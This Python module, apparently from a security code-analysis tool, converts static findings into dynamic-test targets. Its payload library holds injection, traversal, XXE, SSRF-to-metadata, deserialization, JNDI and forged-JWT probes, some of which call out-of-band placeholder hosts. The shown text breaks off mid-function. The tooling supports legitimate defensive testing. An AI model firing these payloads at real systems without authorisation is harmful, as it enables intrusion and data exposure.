"""정적 분석 결과 → DAST(동적 검증) 입력 데이터 (dast_targets.json)

DAST 가 소스를 몰라도 그대로 실행할 수 있게, 후보마다
  - 보낼 요청: 정규화된 경로·메서드·파라미터 위치별 값, 주입할 파라미터
  - 페이로드: 유형·언어별, 결과를 기계가 판정하는 oracle(시간 지연·본문 패턴·헤더·상태·OOB 콜백·응답 차이)
  - 인증: 필요 여부·역할, 자동으로 찾은 로그인 요청, IDOR 는 두 계정 시나리오
  - 근거: 외부 입력 → sink 파일/라인/코드 (DAST 결과를 소스와 다시 맞춰 보기 위함)
을 담는다. 값 자리표시자: {{BASE_URL}} {{OOB_URL}} {{OOB_HOST}} {{user_a.username}} 등 — DAST 쪽에서 채운다.
비밀값(계정 비밀번호·토큰)은 절대 넣지 않는다.
"""
from __future__ import annotations

import json
import re
from collections import defaultdict
from datetime import datetime
from pathlib import Path

from ..common import write_json
from .candidates import outside
from .livewire import FRAME as LIVE, PATH as LIVE_PATH, live_of

SCHEMA = "code-analyzer/dast-targets@1"
MARK = "dast7x31"                 # 반사 확인용 고유 문자열
CALC, CALC_RES = "1337*7", "9359"  # 식 평가 확인 (SSTI/코드 실행)
CANARY = "dast-canary.invalid"    # 외부 리다이렉트 확인용 (예약 TLD: 실제 접속 안 됨)

_CWE = {"SQLI": 89, "NOSQLI": 943, "GRAPHQL": 943, "CMDI": 78, "PATH": 22, "LFI": 98, "SSRF": 918, "XSS": 79, "SSTI": 1336,
        "XXE": 611, "DESER": 502, "CODE": 94, "LDAP": 90, "XPATH": 643, "PROTO": 1321, "REDIRECT": 601, "HEADER": 113,
        "JNDI": 917, "REFLECT": 470, "AUTHZ": 285, "IDOR": 639, "MASS_ASSIGN": 915, "AUTH": 287, "DOS": 400, "RACE": 362, "ABUSE": 799,
        "PAY": 345, "CONTRACT": 284, "LLM": 1426, "GUARD": 693, "MOBILE": 919, "UPLOAD": 434, "TRUST": 501, "STATE_SKIP": 841}

_SQL_ERR = (r"(?i)(SQL syntax|mysql_fetch|ORA-\d{5}|PostgreSQL.*ERROR|psycopg2?\.|pg_query|SQLite(3)?::|sqlite3\.|"
            r"OperationalError|ProgrammingError|unrecognized token|syntax error at or near|Unclosed quotation mark|"
            r"quoted string not properly terminated|SQLSTATE\[|JDBC|Hibernate|near \".*\": syntax error)")
_PASSWD = r"root:[x*]?:0:0:"
_WININI = r"(?i)\[(fonts|extensions|mci extensions)\]"


def _o(kind, **kw):
    return {"type": kind, **kw}


def _delay(ms=4500):
    return _o("time_delay", min_ms=ms, note="기준 요청보다 이만큼 이상 느리면 성공 (두 번 재현 권장)")


def _body(value, regex=False):
    return _o("body_regex" if regex else "body_contains", value=value, absent_in_baseline=True)


def _payloads(cat: str, lang: str, where: str, rule: str = "") -> list[dict]:
    """유형·언어별 페이로드. 각 항목: value, oracle[], unsafe(서비스 영향 가능), note"""
    L = lang or ""
    P = []

    def add(v, oracles, note="", unsafe=False, **kw):
        P.append({"value": v, "oracle": oracles, "unsafe": unsafe, **({"note": note} if note else {}), **kw})
    if cat == "SQLI":
        add("'\"", [_body(_SQL_ERR, True)], "따옴표로 구문 오류 유도 (오류 메시지 노출형)")
        add("' OR '1'='1' -- ", [_o("boolean_diff", pair="' AND '1'='2' -- ")], "참/거짓 쌍의 응답 차이 (문자열 문맥)")
        add("1 OR 1=1", [_o("boolean_diff", pair="1 AND 1=2")], "참/거짓 쌍 (숫자 문맥)")
        add("1' AND SLEEP(5)-- ", [_delay()], "MySQL/MariaDB 시간 지연")
        add("1';SELECT pg_sleep(5)-- ", [_delay()], "PostgreSQL 시간 지연")
        add("1';WAITFOR DELAY '0:0:5'-- ", [_delay()], "SQL Server 시간 지연")
        add("name') UNION SELECT '" + MARK + "'-- ", [_body(MARK)], "UNION 반사 (열 수가 맞을 때)")
    elif cat in ("CMDI",):
        for v in (f";echo {MARK}", f"|echo {MARK}", f"$(echo {MARK})", f"`echo {MARK}`", f"&& echo {MARK}", f"& echo {MARK}"):
            add(v, [_body(MARK)], "명령 출력이 응답에 반사될 때")
        for v in (";sleep 5", "|sleep 5", "$(sleep 5)", "`sleep 5`", "& ping -n 6 127.0.0.1 &"):
            add(v, [_delay()], "출력이 안 보일 때 (Windows 는 ping -n)")
        add(";nslookup {{OOB_HOST}}", [_o("oob_interaction")], "출력·지연 모두 안 보일 때 OOB DNS")
    elif cat in ("PATH", "LFI") and where == "file":
        # 업로드 파일 이름 경로 조작: 저장 위치를 벗어나는지 (저장 결과는 응답/후속 요청으로 확인)
        add({"filename": "../" * 6 + f"{MARK}.txt", "content": MARK, "content_type": "text/plain"},
            [_o("stored_check", value=MARK, note="응답의 저장 경로나 다른 다운로드 기능으로 상위 폴더에 저장됐는지 확인")],
            "파일 이름 ../ 로 저장 경로 탈출", file=True)
    elif cat in ("PATH", "LFI"):
        deep = "../" * 20          # 서버 작업 폴더 깊이를 모름: 루트 위의 ../ 는 무시되므로 넉넉하게
        add(deep + "etc/passwd", [_body(_PASSWD, True)], "리눅스")
        add(deep.replace("/", "\\") + "windows\\win.ini", [_body(_WININI, True)], "윈도")
        add(deep + "windows/win.ini", [_body(_WININI, True)], "윈도 (슬래시)")
        add("..%2f" * 20 + "etc%2fpasswd", [_body(_PASSWD, True)], "URL 인코딩 우회", encoded=True)
        add("/etc/passwd", [_body(_PASSWD, True)], "절대 경로가 그대로 쓰일 때")
        add("....//" * 20 + "etc/passwd", [_body(_PASSWD, True)], "../ 한 번 제거 필터 우회")
    elif cat == "SSTI":
        for v in ("{{" + CALC + "}}", "${" + CALC + "}", "<%= " + CALC + " %>", "#{" + CALC + "}", "{" + CALC + "}", "${{" + CALC + "}}"):
            add(v, [_body(CALC_RES)], "식이 평가되면 9359 가 응답에 나타남")
    elif cat == "XSS":
        add(f"\"'><svg data-{MARK}=1 onload=1>", [_body(f"<svg data-{MARK}=1", False)], "인코딩 없이 그대로 반사되면 성공")
        add(f"javascript:/*{MARK}*/1", [_body(rf"""(?i)(href|src|action|formaction)\s*=\s*["']?javascript:/\*{MARK}""", True)],
            "href/src 속성 문맥 (속성 값으로 들어갈 때만 성공)")
    elif cat == "REDIRECT":
        for v in (f"https://{CANARY}/{MARK}", f"//{CANARY}/{MARK}", f"https:{CANARY}/", f"/\\{CANARY}/"):
            add(v, [_o("header_regex", header="Location", value=rf"^(https?:)?/?[/\\]{re.escape(CANARY)}")], "Location 이 외부 도메인")
    elif cat == "SSRF":
        add("{{OOB_URL}}/" + MARK, [_o("oob_interaction")], "서버가 이 주소로 요청하면 성공")
        add("http://169.254.169.254/latest/meta-data/", [_body(r"(?i)ami-id|instance-id|iam", True)], "클라우드 메타데이터")
        add("http://127.0.0.1:{{TARGET_PORT}}/", [_o("diff_vs_baseline")], "내부 주소 응답 차이")
    elif cat == "XXE":
        for f, rx in (("file:///etc/passwd", _PASSWD), ("file:///c:/windows/win.ini", _WININI)):
            add(f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "{f}">]><r>&e;</r>', [_body(rx, True)],
                "외부 엔티티로 파일 읽기", body=True, content_type="application/xml")
        add('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % e SYSTEM "{{OOB_URL}}/xxe"> %e;]><r/>', [_o("oob_interaction")],
            "OOB (응답에 안 보일 때)", body=True, content_type="application/xml")
    elif cat == "CODE":
        if L in ("python",):
            add(CALC, [_body(CALC_RES)], "eval 결과가 응답에 나타날 때")
            add("__import__('time').sleep(5)", [_delay()], "출력이 안 보일 때")
        elif L in ("javascript", "typescript", "tsx"):
            add(CALC, [_body(CALC_RES)])
            add("(()=>{const e=Date.now()+5000;while(Date.now()<e);return 1})()", [_delay()], "이벤트 루프 지연")
        elif L == "php":
            add(CALC, [_body(CALC_RES)])
            add("sleep(5)", [_delay()])
        elif L == "ruby":
            add(CALC, [_body(CALC_RES)])
            add("sleep(5)", [_delay()])
        else:
            add(CALC, [_body(CALC_RES)])
    elif cat == "NOSQLI" and "prisma" in rule:
        add({"not": ""}, [_o("diff_vs_baseline", expect="more_data_or_auth_bypass")], "연산자 객체 (Prisma, JSON 본문)", json_value=True)
        add({"contains": ""}, [_o("diff_vs_baseline")], "연산자 객체 (글자 칸)", json_value=True)
        if where in ("query", "form"):
            add("[not]=" + MARK, [_o("diff_vs_baseline")], "qs 배열 문법: name[not]=x (Express)", bracket=True)
    elif cat == "NOSQLI":
        add({"$ne": None}, [_o("diff_vs_baseline", expect="more_data_or_auth_bypass")], "연산자 객체 (JSON 본문)", json_value=True)
        add({"$gt": ""}, [_o("diff_vs_baseline")], "연산자 객체", json_value=True)
        add({"$where": "sleep(5000) || true"}, [_delay()], "$where JS 실행 (MongoDB)", json_value=True)
        if where in ("query", "form"):
            add("[$ne]=" + MARK, [_o("diff_vs_baseline")], "qs 배열 문법: name[$ne]=x (Express/PHP)", bracket=True)
    elif cat == "GRAPHQL":
        add('1") { __typename } x: __schema { queryType { name } } #', [_body("queryType")], "다운스트림 GraphQL 쿼리 구조 주입")
    elif cat == "DESER":
        if L == "python":
            add("gAJjdGltZQpzbGVlcApxAEsFhXEBUnECLg==", [_delay()], "pickle: time.sleep(5) (base64, protocol 2)", encoding="base64")
            add("!!python/object/apply:time.sleep [5]", [_delay()], "PyYAML unsafe load")
        elif L in ("javascript", "typescript"):
            add('{"x":"_$$ND_FUNC$$_function(){var e=Date.now()+5000;while(Date.now()<e);}()"}', [_delay()], "node-serialize IIFE")
        elif L in ("java", "kotlin"):
            add("{{YSOSERIAL:URLDNS:{{OOB_URL}}}}", [_o("oob_interaction")], "ysoserial URLDNS 가젯 (DAST 쪽 생성기)")
        elif L == "php":
            add('O:8:"stdClass":0:{}', [_o("diff_vs_baseline")], "unserialize 객체 주입 확인")
        else:
            add("{{DESER_PROBE}}", [_o("oob_interaction")])
    elif cat == "LDAP":
        add("*)(uid=*))(|(uid=*", [_o("diff_vs_baseline")], "필터 확장")
        add("*", [_o("diff_vs_baseline")])
    elif cat == "XPATH":
        add("' or '1'='1", [_o("boolean_diff", pair="' and '1'='2")])
    elif cat == "HEADER":
        add(f"x%0d%0aX-{MARK}:%201", [_o("header_regex", header=f"X-{MARK}", value=".")], "CRLF 로 응답 헤더 추가", encoded=True)
        add(f"x\r\nX-{MARK}: 1", [_o("header_regex", header=f"X-{MARK}", value=".")], "CRLF (원문)")
    elif cat == "UPLOAD":
        add({"filename": f"{MARK}.html", "content": f"<p>{MARK}</p>", "content_type": "text/html"},
            [_o("stored_check", value=MARK, note="업로드된 파일을 다시 요청했을 때 그대로 열리면 성공 (경로는 응답/코드 참고)")],
            "확장자/이름 제한 없음", file=True)
        add({"filename": "../" * 6 + f"{MARK}.txt", "content": MARK, "content_type": "text/plain"},
            [_o("stored_check", value=MARK)], "파일 이름 경로 조작", file=True)
    elif cat == "DOS":
        add("(a+)+$", [_delay(3000)], "ReDoS 패턴 (패턴 입력일 때)", unsafe=True)
        add("a" * 40 + "!", [_delay(3000)], "ReDoS 입력 (패턴 고정일 때)", unsafe=True)
    elif cat == "PROTO":
        add({"__proto__": {MARK: 1}}, [_o("diff_vs_baseline")], "프로토타입 오염 (JSON 본문)", json_value=True)
        add({"constructor": {"prototype": {MARK: 1}}}, [_o("diff_vs_baseline")], json_value=True)
    elif cat == "JNDI":
        add("${jndi:ldap://{{OOB_HOST}}/" + MARK + "}", [_o("oob_interaction")])
    elif cat == "AUTH" and re.search(r"(?i)jwt|token|verify|signature", rule or ""):
        # 서명 검증을 끈 JWT: 서명 없는 토큰(alg none)을 다른 사용자 신원으로 만들어 보낸다
        add("{{JWT_NONE:user_b}}", [_o("login_as", account="user_b", note="응답이 성공(2xx/3xx)이고 세션이 user_b 로 잡히면 성공")],
            "alg=none 위조 토큰 (클레임 email/sub/username/user_id 에 대상 계정 값)", token=True)
        add("{{JWT_HS256:user_b:secret}}", [_o("login_as", account="user_b")], "약한 공용 키(secret)로 서명한 위조 토큰", token=True)
    return P


_WHERE = {"args": "query", "query": "query", "values": "query", "request": "query", "get": "query", "query_params": "query",
          "form": "form", "post": "form", "forms": "form", "query/form": "query_or_form", "form(객체 바인딩)": "form",
          "json": "json", "body": "body", "data": "body", "get_json": "json", "media": "json", "graphql": "graphql",
          "path": "path", "path_params": "path", "view_args": "path", "match_info": "path",
          "cookies": "cookie", "cookie": "cookie", "headers": "header", "header": "header",
          "files": "file", "multipart": "file", "file": "file"}


def _norm_path(p: str) -> tuple[str, list[str]]:
    """프레임워크 경로 문법 → {name} 형태"""
    p = p or "/"
    p = re.sub(r"<(?:\w+:)?(\w+)>", r"{\1}", p)                 # Flask <int:pid>
    p = re.sub(r"\{(\w+)(?::[^}]*)?\??\}", r"{\1}", p)          # {id:int} {id?}
    p = re.sub(r"(?<=/):(\w+)\??", r"{\1}", p)                   # Express :id
    p = re.sub(r"\(\?P<(\w+)>[^)]*\)", r"{\1}", p)              # Django re_path
    p = re.sub(r"/\*+$", "", p) or "/"
    return p, re.findall(r"\{(\w+)\}", p)


def _sample(name: str, typ: str = "") -> str:
    n = (name or "").lower()
    if re.search(r"(^|_)(id|pk|no|num)$|id$", n) or (typ or "").lower() in ("int", "integer", "long", "number"):
        return "1"
    if "mail" in n:
        return "dast@example.com"
    if "url" in n or "uri" in n or "link" in n:
        return "https://example.com/"
    if "date" in n:
        return "2024-01-01"
    return "test"


def _cat_lang(c, findings):
    fi = c.get("finding_idx")
    f = findings[fi] if fi is not None and 0 <= fi < len(findings) else None
    return f


class _Builder:
    def __init__(self, g, findings, cands, priorities=("P1", "P2")):
        self.g, self.findings, self.cands = g, findings, cands
        self.priorities = set(priorities)
        self.profiles = getattr(g, "entry_profiles", None) or {}
        self.la = getattr(g, "_logic", None)
        self._entry_spans = None

    # ------------------------------------------------------------ 공통
    def entry_of(self, c) -> str | None:
        """후보가 속한 진입점 fid"""
        if c.get("type") in ("AUTHZ", "MASS_ASSIGN", "RACE", "ABUSE", "STATE", "STATE_SKIP", "IDOR", "PAY", "LLM", "GUARD") and c.get("fid") in self.g.entries:
            return c["fid"]
        front = (c.get("entry") or {}).get("from") or {}
        if front.get("first") and front.get("fid") in self.g.entries:          # 안쪽 서비스의 결함: 밖에서는 맨 앞의 주소로만 부를 수 있다
            return front["fid"]
        if (c.get("facts") or {}).get("entry_fid") in self.g.entries:          # 안쪽 함수에서 찾은 것: 거기에 이르는 진입점
            return c["facts"]["entry_fid"]
        for st in (c.get("facts") or {}).get("path") or []:
            if st.get("kind") == "entry":
                if st.get("fid") in self.g.entries:
                    return st["fid"]
                lab = st.get("label")
                hit = next((f for f in self.g.entries_by_label(lab or "") if self.g.entries[f]["file"] == st.get("file")), None)
                if hit:
                    return hit
        # 템플릿 후보: 그 줄을 감싸는 함수가 진입점이면
        if self._entry_spans is None:          # (repo, file) → 진입점 함수 범위 (후보마다 전체 함수를 훑지 않도록 한 번만 색인)
            self._entry_spans = {}
            for fid in self.g.entries:
                fn = self.g.funcs.get(fid)
                if fn:
                    self._entry_spans.setdefault((fn.get("repo"), fn.get("file")), []).append(
                        (fn["line"], fn.get("end_line") or fn["line"], fid))
        best, ln = None, int(c.get("line") or 0)
        for start, end, fid in self._entry_spans.get((c.get("repo"), c.get("file")), ()):
            if start <= ln <= end and (best is None or start > best[0]):
                best = (start, fid)
        return best[1] if best else None

    def role_of(self, efid) -> str | None:
        p = self.profiles.get(efid) or {}
        txt = " ".join((r.get("detail") or "") + " " + (r.get("code") or "") for r in p.get("role") or [])
        a = (self.g.auth.get(efid) or {}).get("decisive") or {}
        txt += " " + (a.get("detail") or "")
        fn = self.g.funcs.get(efid) or {}
        for an in fn.get("annotations") or []:          # @role_required("admin") / @PreAuthorize("hasRole('ADMIN')")
            if re.search(r"(?i)role|perm|admin|authori[sz]e|secured|staff|superuser|can", an.get("name", "")):
                txt += " " + an.get("name", "") + " " + " ".join(map(str, an.get("args") or [])) + " " + \
                    " ".join(map(str, (an.get("kv") or {}).values()))
        for r in ("admin", "superuser", "manager", "operator", "staff", "owner"):
            if re.search(rf"(?i)(\b|_){r}\b", txt):
                return r
        m = re.search(r"(?-i:ROLE_([A-Z]\w*))", txt)
        return m.group(1).lower() if m else None

    def auth_of(self, efid) -> dict:
        st = (self.g.auth.get(efid) or {}).get("status", "UNKNOWN")
        role = self.role_of(efid)
        return {"required": st in ("REQUIRED", "LIKELY"), "status": st, "role": role,
                "as": "admin" if role in ("admin", "superuser", "staff", "manager", "operator") else ("user_a" if st in ("REQUIRED", "LIKELY") else None),
                "also_try_unauthenticated": st != "PUBLIC"}

    def request_of(self, efid, inputs):
        e = self.g.entries[efid]
        path, pvars = _norm_path(e.get("path") or "/")
        gql = re.match(r"^(.*?)#(Query|Mutation|Subscription|\w+)\.(\w+)$", path)
        locs = {}
        for i in inputs or []:
            nm = i.get("name")
            if not nm or nm.startswith("("):
                if i.get("whole"):
                    locs.setdefault("body", {})["(본문 전체)"] = ""
                continue
            w = self.loc_of(i.get("where"), efid)
            locs.setdefault(w, {})[nm] = _sample(nm, i.get("type", ""))
        for v in pvars:
            locs.setdefault("path", {}).setdefault(v, _sample(v))
        meth = (e.get("method") or "ANY").upper()
        if "," in meth or meth in ("ANY", "ALL", "USE", "", "*"):
            vs = [v.strip() for v in meth.split(",")] if "," in meth else ["GET", "POST"]
            meth = next((v for v in vs if (v in ("POST", "PUT", "PATCH")) == any(k in locs for k in ("form", "json", "file", "body"))), vs[0])
        if "query_or_form" in locs:
            locs.setdefault("form" if meth in ("POST", "PUT", "PATCH") else "query", {}).update(locs.pop("query_or_form"))
        req = {"method": meth, "path": path, "path_params": locs.get("path", {}), "query": locs.get("query", {}),
               "form": locs.get("form", {}), "json": locs.get("json", {}), "headers": locs.get("header", {}),
               "cookies": locs.get("cookie", {}), "files": {k: {"filename": "test.txt", "content": "test"} for k in locs.get("file", {})},
               "body": None, "content_type": None}
        if req["files"]:
            req["content_type"] = "multipart/form-data"
        elif req["json"]:
            req["content_type"] = "application/json"
        elif req["form"]:
            req["content_type"] = "application/x-www-form-urlencoded"
        if gql:
            base, op, field = gql.group(1) or "/graphql", gql.group(2), gql.group(3)
            args = locs.get("graphql", {})
            kw = "mutation" if op == "Mutation" else ("subscription" if op == "Subscription" else "query")
            req.update({"method": "POST", "path": base or "/graphql", "content_type": "application/json",
                        "graphql": {"operation": kw, "field": field, "args": args,
                                    "query_template": kw + " { " + field + ("(" + ", ".join(f'{a}: {{{{{a}}}}}' for a in args) + ")" if args else "") + " }",
                                    "note": "인자 값은 JSON 리터럴로 치환 (문자열이면 \"...\"). 반환이 객체면 선택 집합 { __typename } 추가"}})
        if e.get("framework") == LIVE:                       # 모든 컴포넌트가 한 주소를 쓴다. 무엇을 부를지는 본문에 적는다
            part = live_of(self.g).sent(e, self.g.funcs.get(efid) or {}, [i["name"] for i in inputs or [] if i.get("where") == LIVE], _sample)
            req.update({"method": "POST", "path": LIVE_PATH.rstrip("#"), "query": {}, "form": {}, "content_type": "application/json", "headers": {"X-Livewire": "true"},
                        "json": {"_token": "{{CSRF}}", "components": [part]},
                        "livewire": {"component": e["path"][len(LIVE_PATH):].rpartition(".")[0], "action": e["path"].rpartition(".")[2], "page": (self.g.auth.get(efid) or {}).get("page"),
                                     "note": "보내기 전에 page 를 같은 세션으로 열어, HTML 의 wire:snapshot 값을 {{SNAPSHOT}} 에, data-csrf 값을 {{CSRF}} 에 넣는다. 주소는 HTML 의 data-update-uri 가 우선이다"}})
        return req

    @staticmethod
    def _spot(req: dict, name: str) -> str:
        """Livewire 본문에서 이 이름의 값이 놓인 자리: components.0.updates.term · components.0.calls.0.params.0"""
        part = req["json"]["components"][0]
        hit = next((k for k in part["updates"] if k == name or k.startswith(name + ".")), None)
        return f"components.0.updates.{hit}" if hit is not None else ""

    def loc_of(self, where, efid):
        """입력 위치 이름 → 요청 위치 (이름 있는 본문 필드는 JS/TS 면 json, 그 외 form)"""
        w = _WHERE.get((where or "").lower(), "query")
        if w == "body":
            w = "json" if (self.g.funcs.get(efid) or {}).get("lang") in ("javascript", "typescript", "tsx") else "form"
        return w

    def injection_points(self, c, inputs, efid=None):
        """sink 까지 흐른 입력: 경로 단계의 흐름 설명/코드에 이름이 나오는 입력"""
        steps = (c.get("facts") or {}).get("path") or []
        txt = " ".join((s.get("flow") or "") + " " + (s.get("code") or "") for s in steps)
        pts = []
        for i in inputs or []:
            nm = i.get("name") or ""
            if nm.startswith("("):
                if i.get("whole"):
                    pts.append({"in": "body", "name": None})
                continue
            if re.search(rf"(?<![\w$]){re.escape(nm)}(?![\w])", txt):
                pts.append({"in": self.loc_of(i.get("where"), efid), "name": nm})
        if not pts:
            pts = [{"in": self.loc_of(i.get("where"), efid), "name": i.get("name")}
                   for i in inputs or [] if i.get("name") and not i["name"].startswith("(")]
        return pts

    def evidence(self, c):
        steps = (c.get("facts") or {}).get("path") or []
        out = {"candidate_key": c.get("key"), "rule": (c.get("facts") or {}).get("rule"), "file": c.get("file"),
               "line": c.get("line"), "repo": c.get("repo"), "function": c.get("fn"),
               "flow": [{"kind": s.get("kind"), "file": s.get("file"), "line": s.get("line"), "code": (s.get("code") or "")[:200],
                         "flow": (s.get("flow") or "")[:200]} for s in reversed(steps)]}
        if not steps:
            out["flow"] = [{"kind": e.get("kind"), "file": e.get("file"), "line": e.get("line"), "code": (e.get("code") or "")[:200],
                            "detail": (e.get("detail") or "")[:200]} for e in (c.get("evidence") or [])[:6]]
        return out

    def lang_of(self, c, efid):
        f = _cat_lang(c, self.findings)
        if f:
            return f.get("lang") or (self.g.funcs.get(f["sink"].get("fid"), {}) or {}).get("lang", "")
        return (self.g.funcs.get(efid) or {}).get("lang", "")

    # ------------------------------------------------------------ 로그인 요청 자동 탐지
    def login_profiles(self):
        out = []
        for fid, e in self.g.entries.items():
            path = e.get("path") or ""
            if not re.search(r"(?i)(^|/)(login|log-in|signin|sign-in|sign_in|session|sessions|token|authenticate|auth)(/|$|\.)", path):
                continue
            p = self.profiles.get(fid) or {}
            ins = p.get("inputs") or []
            pw = next((i for i in ins if re.search(r"(?i)pass(word)?|passwd|pwd|secret", i.get("name") or "")), None)
            us = next((i for i in ins if re.search(r"(?i)^(user(name)?|login|email|mail|account|id|uid)$", i.get("name") or "")), None)
            if not pw:
                continue
            req = self.request_of(fid, ins)
            req["method"] = "POST" if req["method"] in ("GET", "ANY") and e.get("method", "ANY") == "ANY" else req["method"]
            loc = "json" if req["json"] else "form"
            for k in ("query", "form", "json"):
                if pw["name"] in req[k]:
                    loc = k
            req[loc][pw["name"]] = "{{account.password}}"
            if us:
                for k in ("query", "form", "json"):
                    if us["name"] in req[k]:
                        req[k][us["name"]] = "{{account.username}}"
            out.append({"method": req["method"], "path": req["path"], "request": req,
                        "username_field": us["name"] if us else None, "password_field": pw["name"],
                        "session": "cookie (Set-Cookie 를 유지) 또는 응답 본문의 토큰을 Authorization: Bearer 로",
                        "source": {"file": e["file"], "line": e["line"]}})
        return out

    # ------------------------------------------------------------ 후보 → 대상
    def build(self) -> dict:
        targets, skipped = [], defaultdict(int)
        seen = set()
        logins = {(lg["method"], lg["path"]): lg for lg in self.login_profiles()}
        for c in self.cands:
            typ, cat, prio = c.get("type"), c.get("cat"), c.get("priority")
            if prio not in self.priorities:
                skipped[f"{prio}(전수 점검용, 제외)"] += 1
                continue
            efid = self.entry_of(c)
            if efid is None:
                skipped["진입점 없음 (설정/정적 항목)"] += 1
                continue
            if (self.g.entries[efid].get("method") or "").upper() in ("EVENT", "MQ", "IPC", "CRON", "CLI", "TASK", "WS", "MCP", "TOOL", "RPC", "GRPC", "BOT"):
                skipped["HTTP 가 아닌 진입점 (이벤트/큐/IPC/WebSocket/AI 도구)"] += 1
                continue
            p = self.profiles.get(efid) or {}
            inputs = (c.get("facts") or {}).get("inputs") or p.get("inputs") or []
            req = self.request_of(efid, inputs)
            lang = self.lang_of(c, efid)
            t = {"id": c.get("key"), "priority": prio, "category": cat, "type": typ, "cwe": c.get("cwe") or _CWE.get(cat),
                 "title": c.get("title"), "confidence": (c.get("facts") or {}).get("confidence") or ("high" if prio == "P1" else "medium"),
                 "exposure": (self.g.exposure.get(efid) or {}).get("status"),
                 "endpoint": {"method": req["method"], "path": req["path"], "framework": self.g.entries[efid].get("framework"),
                              "external_paths": outside(c).get("external_paths") or []},
                 "request": req, "auth": self.auth_of(efid), "evidence": self.evidence(c), "lang": lang}
            lg = logins.get((req["method"], req["path"]))
            if lg:
                # 로그인 요청 자체: 올바른 계정 값을 넣어야 그 뒤 코드(리다이렉트 등)에 도달한다
                for k in ("query", "form", "json"):
                    for f, ph in ((lg["username_field"], "{{account.username}}"), (lg["password_field"], "{{account.password}}")):
                        if f and f in req[k]:
                            req[k][f] = ph
                t["auth"] = {"required": False, "status": "LOGIN_ENDPOINT", "role": None, "as": "user_a",
                             "login_request": True, "note": "이 요청이 로그인이다: {{account.*}} 에 as 계정 값을 넣어 보냄"}
            if typ in ("INJECTION", "TEMPLATE") and cat in _CWE and cat not in ("AUTHZ", "IDOR", "MASS_ASSIGN", "RACE", "STATE_SKIP"):
                pts = self.injection_points(c, inputs, efid)
                if not pts:
                    skipped["주입 지점(외부 입력) 없음"] += 1
                    continue
                if "livewire" in req:                        # 값이 놓이는 자리까지 적는다
                    takes = [n for n, _t, _m in live_of(self.g).args(self.g.funcs.get(efid) or {})]
                    for x in pts:
                        x.update({"in": "json", "at": self._spot(req, x["name"] or "") or (f"components.0.calls.0.params.{takes.index(x['name'])}" if x["name"] in takes and req["json"]["components"][0]["calls"]
                                                                                           else "components.0.updates." + next(iter(req["json"]["components"][0]["updates"]), ""))})
                pl = _payloads(cat, lang, pts[0]["in"], (c.get("facts") or {}).get("rule") or c.get("title") or "")
                if not pl:
                    skipped[f"페이로드 없는 유형 {cat}"] += 1
                    continue
                t["test"] = {"kind": "injection", "injection_points": pts, "payloads": pl,
                             "baseline": "같은 요청을 기본값으로 먼저 보내 응답 시간·본문·상태를 기록 (oracle 비교 기준)"}
            elif cat in ("AUTHZ", "IDOR"):
                ids = [i["name"] for i in inputs if i.get("id_like")]
                t["test"] = {"kind": "authz", "id_params": ids,
                             "steps": ["user_a 로 로그인해 user_a 소유 리소스 id 를 확보 (요청 템플릿 값 1 대신)",
                                       "user_a 로 요청 → 기준 응답 기록",
                                       "user_b 로 같은 요청 (id 는 user_a 것)",
                                       "비로그인으로 같은 요청"],
                             "vulnerable_if": [_o("status_in", values=[200, 201, 204], as_="user_b"),
                                               _o("body_similar_to_owner", min_ratio=0.9, as_="user_b")],
                             "safe_if": [_o("status_in", values=[401, 403, 404])],
                             "flags": c.get("flags", [])[:6]}
                if t["auth"]["role"]:
                    t["test"]["steps"].append(f"역할 {t['auth']['role']} 이 아닌 일반 계정으로도 요청")
            elif cat == "MASS_ASSIGN":
                extra = list(dict.fromkeys(((c.get("facts") or {}).get("sensitive") or []) +
                                           ((c.get("facts") or {}).get("not_sent_by_frontend") or []))) or \
                    ["role", "is_admin", "isAdmin", "admin", "owner_id", "user_id", "clinic_id", "tenant_id", "balance", "verified"]
                t["test"] = {"kind": "mass_assignment", "extra_fields": {k: ("admin" if "role" in k.lower() else
                                                                             True if re.match(r"(?i)^is|admin|verified", k) else 999999)
                                                                        for k in extra[:12]},
                             "steps": ["정상 요청 본문에 extra_fields 를 더해 전송", "대상 객체를 다시 조회해 필드가 바뀌었는지 확인"],
                             "vulnerable_if": [_o("field_persisted")]}
                if req["content_type"] is None:
                    req["content_type"] = "application/json"
            elif cat == "RACE":
                t["test"] = {"kind": "race", "parallel": 20, "steps": ["같은 요청을 동시에 20개 전송 (single-packet 권장)"],
                             "vulnerable_if": [_o("effect_count_exceeds", value=1, note="한 번만 처리돼야 할 일이 여러 번 처리됨")],
                             "unsafe": True}
            else:
                skipped[f"동적 시험 방법 없음 ({cat})"] += 1
                continue
            at = req["path"] + ("#" + req["livewire"]["component"] + "." + req["livewire"]["action"] if "livewire" in req else "")
            k = (req["method"], at, cat, json.dumps((t.get("test") or {}).get("injection_points"), sort_keys=True))
            if k in seen:
                skipped["중복 (같은 요청·유형)"] += 1
                continue
            seen.add(k)
            t["raw_request"] = _raw(req, t["auth"])
            targets.append(t)
        rank = {"P1": 0, "P2": 1, "P3": 2}
        targets.sort(key=lambda t: (rank.get(t["priority"], 9), t["category"], t["request"]["path"]))
        roles = sorted({t["auth"]["as"] for t in targets if t["auth"].get("as")} | ({"user_a", "user_b"} if any(
            (t.get("test") or {}).get("kind") == "authz" for t in targets) else set()))
        return {"schema": SCHEMA, "generated_at": datetime.now().isoformat(timespec="seconds"),
                "placeholders": {"{{BASE_URL}}": "대상 서비스 기본 URL (예: https://staging.example.com)",
                                 "{{SNAPSHOT}} / {{CSRF}}": "Livewire 화면을 연 뒤 HTML 에서 읽는 값 (request.livewire.note)",
                                 "{{OOB_URL}} / {{OOB_HOST}}": "OOB 콜백 수신 주소 (interactsh/Burp Collaborator 등)",
                                 "{{TARGET_PORT}}": "대상 서비스 포트",
                                 "{{account.username}} / {{account.password}}": "로그인할 계정 (DAST 설정에서 채움, 이 파일엔 없음)"},
                "accounts_needed": roles, "login": self.login_profiles(),
                "summary": {"targets": len(targets), "by_category": _count(targets, "category"), "by_priority": _count(targets, "priority"),
                            "skipped": dict(skipped)},
                "targets": targets}


def _count(ts, k):
    out = defaultdict(int)
    for t in ts:
        out[t[k]] += 1
    return dict(out)


def _raw(req, auth) -> str:
    """사람이 읽거나 Burp Repeater 에 붙일 원문 요청 (자리표시자 포함)"""
    from urllib.parse import urlencode, quote
    path = req["path"]
    for k, v in (req.get("path_params") or {}).items():
        path = path.replace("{" + k + "}", quote(str(v)))
    if req.get("query"):
        path += "?" + urlencode(req["query"])
    lines = [f"{req['method']} {path} HTTP/1.1", "Host: {{HOST}}"]
